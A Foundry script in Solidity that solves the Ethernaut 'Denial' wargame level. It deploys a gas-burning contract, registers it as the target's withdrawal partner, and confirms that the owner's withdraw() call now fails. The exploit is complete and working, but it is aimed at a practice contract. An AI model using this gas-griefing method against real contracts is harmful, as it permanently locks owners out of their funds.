// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Script, console2} from "forge-std/Script.sol";
import {IDenial} from "../src/interfaces/IDenial.sol";
import {DenialAttack} from "../src/attackers/DenialAttack.sol";

contract DenialScript is Script {
    function run() external {
        uint256 privateKey = vm.envUint("PRIVATE_KEY");
        address instance = vm.envAddress("INSTANCE_ADDRESS");

        IDenial target = IDenial(instance);
        
        if(address(target).balance == 0) {
            vm.deal(instance, 1 ether);
            console2.log("Funded Denial instance with 1 ETH");
        }

        console2.log("--- Denial Exploit ---");
        console2.log("Target Instance:", instance);
        console2.log("Partner Before :", target.partner());
        console2.log("Target Balance :", target.contractBalance());

        vm.startBroadcast(privateKey);

        // 1. Deploy gas-burning partner contract
        DenialAttack attackerContract = new DenialAttack();
        console2.log("Deployed DenialAttack at:", address(attackerContract));

        // 2. Register DenialAttack as the withdrawal partner
        target.setWithdrawPartner(address(attackerContract));

        vm.stopBroadcast();

        console2.log("Partner After  :", target.partner());
        require(target.partner() == address(attackerContract), "Exploit failed: partner not set");

        // Local check: verify withdraw() with 1,000,000 gas fails
        (bool ok,) = instance.call{gas: 1_000_000}(abi.encodeWithSignature("withdraw()"));
        require(!ok, "Exploit failed: withdraw() still succeeded with 1,000,000 gas");

        console2.log(">>> SUCCESS! Owner is permanently denied from withdrawing! Submit instance in Ethernaut. <<<");
    }
}
